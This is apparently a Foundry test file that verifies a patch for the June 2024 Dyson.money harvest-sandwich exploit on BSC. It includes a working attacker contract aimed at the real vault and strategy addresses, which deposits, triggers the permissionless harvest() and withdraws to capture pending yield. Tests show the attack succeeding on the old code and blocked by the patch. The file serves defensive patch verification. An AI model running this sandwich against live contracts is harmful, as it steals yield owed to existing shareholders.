// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Dyson.money harvest sandwich (BSC, June 2024).
//
// The fix (patch/fix.diff): the strategy's beforeDeposit(), which DysonVault.deposit()
// calls before it prices new shares, now always runs _harvest() instead of only when the
// manager-set harvestOnDeposit flag is on. Pending DYS rewards are turned into `want` and
// credited to the existing shareholders before a new depositor's shares are minted, so a
// deposit -> harvest() -> withdraw sandwich only gets the depositor's own LP back.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/contracts/strategies/bnbchain/StrategyCommonSolidlyHybridPoolLP.sol) compiled
// with the on-chain implementation's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. It is etched over the strategy implementation behind the proxy.
//
// Run offline: _shared/run_poc.sh 2024-06-Dyson_money_exp --match-path test/Dyson_money_patch.sol -vv

interface IERC20D {
    function approve(address spender, uint256 value) external returns (bool);
    function transfer(address to, uint256 value) external returns (bool);
    function balanceOf(address owner) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface IOvnExchange {
    struct MintParams {
        address asset;
        uint256 amount;
        string referral;
    }

    function mint(MintParams calldata params) external returns (uint256);
    function redeem(address _asset, uint256 _amount) external returns (uint256);
}

interface IStrategy {
    function harvest() external;
    function balanceOf() external view returns (uint256);
    function rewardsAvailable() external view returns (uint256);
    function harvestOnDeposit() external view returns (bool);
}

interface IPair is IERC20D {
    function mint(address to) external returns (uint256 liquidity);
    function burn(address to) external returns (uint256 amount0, uint256 amount1);
}

interface IVault is IERC20D {
    function deposit(uint256 amount) external;
    function depositAll() external;
    function withdrawAll() external;
    function balance() external view returns (uint256);
    function getPricePerFullShare() external view returns (uint256);
}

IOvnExchange constant USDTPLUS_MINTER = IOvnExchange(0xd3F827C0b1D224aeBCD69c449602bBCb427Cb708);
IOvnExchange constant USDPLUS_MINTER = IOvnExchange(0x5A8EEe279096052588DfCc4e8b466180490DB821);
IStrategy constant STRATEGY = IStrategy(0x2b9BDa587ee04fe51C5431709afbafB295F94bB4); // proxy
address constant STRATEGY_IMPL = 0xaFF18b43Dfb44d9b56C2B88e8569b3B0880C2a56; // vulnerable implementation
IERC20D constant USDT = IERC20D(0x55d398326f99059fF775485246999027B3197955);
IERC20D constant USDC = IERC20D(0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d);
IERC20D constant USDPLUS_T = IERC20D(0x5335E87930b410b8C5BB4D43c3360ACa15ec0C8C); // "Usdt" in the PoC (token0)
IERC20D constant USDPLUS_C = IERC20D(0xe80772Eaf6e2E18B651F160Bc9158b2A5caFCA65); // "USDPLUS" in the PoC (token1)
IPair constant PAIR = IPair(0x1561D9618dB2Dcfe954f5D51f4381fa99C8E5689); // `want`
IVault constant VAULT = IVault(0x2836B64a39d5B73d8f534c9fd6c6ABD81df2beB7);

/// The DeFiHackLabs attack from test/Dyson_money_exp.sol (same constants, same calls; it is
/// also the Playground's synthetic exploit), moved into its own contract so it can run
/// against both versions.
contract DysonAttacker {
    function run() external {
        _approveAll();
        _buildLpAndSandwich();
        USDTPLUS_MINTER.redeem(address(USDT), 15_000 ether);
        USDPLUS_MINTER.redeem(address(USDC), 18_000 * 1e6);
    }

    /// Same sandwich, but the unwind redeems whatever the attacker actually got back
    /// instead of the PoC's hardcoded 15,000 / 18,000.
    function runAdaptive() external {
        _approveAll();
        _buildLpAndSandwich();
        USDTPLUS_MINTER.redeem(address(USDT), USDPLUS_T.balanceOf(address(this)));
        USDPLUS_MINTER.redeem(address(USDC), USDPLUS_C.balanceOf(address(this)));
    }

    function _buildLpAndSandwich() internal {
        USDPLUS_MINTER.mint(IOvnExchange.MintParams({asset: address(USDC), amount: 901 ether, referral: "test"}));
        USDTPLUS_MINTER.mint(IOvnExchange.MintParams({asset: address(USDT), amount: 901 ether, referral: "test"}));

        USDPLUS_T.transfer(address(PAIR), 748 ether);
        USDPLUS_C.transfer(address(PAIR), 900_639_600);
        PAIR.mint(address(this));

        VAULT.depositAll();
        STRATEGY.harvest(); // the permissionless harvest
        VAULT.withdrawAll();

        PAIR.transfer(address(PAIR), PAIR.balanceOf(address(this)));
        PAIR.burn(address(this));
    }

    function _approveAll() internal {
        USDT.approve(address(USDTPLUS_MINTER), type(uint256).max);
        USDPLUS_T.approve(address(USDTPLUS_MINTER), type(uint256).max);
        USDC.approve(address(USDPLUS_MINTER), type(uint256).max);
        USDPLUS_C.approve(address(USDPLUS_MINTER), type(uint256).max);
        PAIR.approve(address(VAULT), type(uint256).max);
    }
}

contract DysonMoneyPatchTest is Test {
    uint256 constant SEED = 910 ether; // per token, as in the PoC's setUp()
    string constant PATCHED_RUNTIME = "patch/runtime/0xaff18b43dfb44d9b56c2b88e8569b3b0880c2a56.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 39_684_702);
        vm.label(address(STRATEGY), "Strategy(proxy)");
        vm.label(STRATEGY_IMPL, "StrategyImpl");
        vm.label(address(VAULT), "DysonVault");
        vm.label(address(PAIR), "want");
    }

    function _applyPatch() internal {
        vm.etch(STRATEGY_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (DysonAttacker attacker) {
        attacker = new DysonAttacker{salt: keccak256("dyson-patch")}();
        deal(address(USDT), address(attacker), SEED);
        deal(address(USDC), address(attacker), SEED);
    }

    /// Control: on the original code the sandwich captures the pending yield.
    function test_vulnerable_harvestSandwichStealsYield() public {
        uint256 pending = STRATEGY.rewardsAvailable();
        uint256 stratBefore = STRATEGY.balanceOf();
        DysonAttacker attacker = _newAttacker();
        attacker.run();
        uint256 usdtAfter = USDT.balanceOf(address(attacker));
        uint256 usdcAfter = USDC.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pending DYS before", pending, 18);
        emit log_named_uint("vulnerable: strategy LP before", stratBefore);
        emit log_named_uint("vulnerable: strategy LP after", STRATEGY.balanceOf());
        emit log_named_decimal_uint("vulnerable: attacker USDT after", usdtAfter, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDC after", usdcAfter, 18);
        assertEq(usdtAfter, 15_003 ether, "attacker ends with 15,003 USDT");
        assertGt(usdcAfter, 18_000 ether, "attacker ends with > 18,000 USDC");
        assertLt(STRATEGY.balanceOf(), stratBefore + 1e14, "harvested LP left with the attacker");
    }

    /// The patched strategy: the same attack reverts in its unwind ("Not enough tokens to
    /// redeem"), because the attacker only gets its own LP back and never holds the 15,000
    /// USDPlus it tries to redeem.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 stratBefore = STRATEGY.balanceOf();
        uint256 pending = STRATEGY.rewardsAvailable();
        DysonAttacker attacker = _newAttacker();
        vm.expectRevert(bytes("Not enough tokens to redeem"));
        attacker.run();
        emit log_named_decimal_uint("patched: attacker USDT after", USDT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: attacker USDC after", USDC.balanceOf(address(attacker)), 18);
        assertEq(USDT.balanceOf(address(attacker)), SEED, "attacker USDT unchanged");
        assertEq(USDC.balanceOf(address(attacker)), SEED, "attacker USDC unchanged");
        assertEq(STRATEGY.balanceOf(), stratBefore, "strategy position untouched");
        assertEq(STRATEGY.rewardsAvailable(), pending, "pending rewards still owed to the existing holders");
    }

    /// The same sandwich with an unwind that redeems what it actually got back: no profit,
    /// and the harvested yield stays in the strategy for the existing shareholders.
    function test_patched_adaptiveSandwichNoProfit() public {
        _applyPatch();
        uint256 stratBefore = STRATEGY.balanceOf();
        uint256 ppsBefore = VAULT.getPricePerFullShare();
        DysonAttacker attacker = _newAttacker();
        attacker.runAdaptive();
        uint256 usdtAfter = USDT.balanceOf(address(attacker));
        uint256 usdcAfter = USDC.balanceOf(address(attacker));
        emit log_named_decimal_uint("patched/adaptive: attacker USDT after", usdtAfter, 18);
        emit log_named_decimal_uint("patched/adaptive: attacker USDC after", usdcAfter, 18);
        emit log_named_uint("patched/adaptive: strategy LP before", stratBefore);
        emit log_named_uint("patched/adaptive: strategy LP after", STRATEGY.balanceOf());
        emit log_named_decimal_uint("patched/adaptive: price per share before", ppsBefore, 18);
        emit log_named_decimal_uint("patched/adaptive: price per share after", VAULT.getPricePerFullShare(), 18);
        // Both stables are 18-decimal on BSC: the attacker cannot end with more than it started.
        assertLe(usdtAfter + usdcAfter, 2 * SEED, "no profit");
        // The harvest's ~1.7e16 LP stays in the strategy for the shareholders who earned it.
        assertGt(STRATEGY.balanceOf(), 1e16, "harvested LP stays in the strategy");
        assertGt(VAULT.getPricePerFullShare(), ppsBefore, "existing shares gained the yield");
    }

    /// Functionality: an honest deposit harvests first, mints shares at the post-harvest
    /// price, and a withdraw returns the depositor's own LP (minus the strategy's withdrawal
    /// fee, if one is set). A second deposit a day later (nothing left to harvest at this
    /// fork state) still works.
    function test_patched_depositHarvestsFirstAndWithdrawReturnsOwnLp() public {
        _applyPatch();
        assertFalse(STRATEGY.harvestOnDeposit(), "flag is still off on-chain");
        address alice = makeAddr("alice");
        uint256 lp = 1e14;
        deal(address(PAIR), alice, 2 * lp);

        uint256 pending = STRATEGY.rewardsAvailable();
        assertGt(pending, 0, "rewards pending before the deposit");
        vm.startPrank(alice, alice);
        PAIR.approve(address(VAULT), type(uint256).max);
        VAULT.deposit(lp);
        vm.stopPrank();
        assertEq(STRATEGY.rewardsAvailable(), 0, "deposit harvested the pending rewards first");
        uint256 aliceValue = (VAULT.balance() * VAULT.balanceOf(alice)) / VAULT.totalSupply();
        emit log_named_uint("alice LP deposited", lp);
        emit log_named_uint("alice shares' LP value", aliceValue);
        assertApproxEqRel(aliceValue, lp, 1e15, "shares priced at the post-harvest balance");

        // A second deposit a day later still succeeds (its harvest finds no new DYS here).
        vm.warp(block.timestamp + 1 days);
        vm.roll(block.number + 28_800);
        uint256 later = STRATEGY.rewardsAvailable();
        emit log_named_decimal_uint("DYS accrued after 1 day", later, 18);
        vm.prank(alice, alice);
        VAULT.deposit(lp);
        assertEq(STRATEGY.rewardsAvailable(), 0, "second deposit harvested too");

        uint256 before = PAIR.balanceOf(alice);
        vm.prank(alice, alice);
        VAULT.withdrawAll();
        uint256 got = PAIR.balanceOf(alice) - before;
        emit log_named_uint("alice LP withdrawn", got);
        assertEq(VAULT.balanceOf(alice), 0, "shares burned");
        assertGe(got, (2 * lp * 998) / 1000, "withdraw returns the deposits (minus any withdrawal fee)");
    }
}
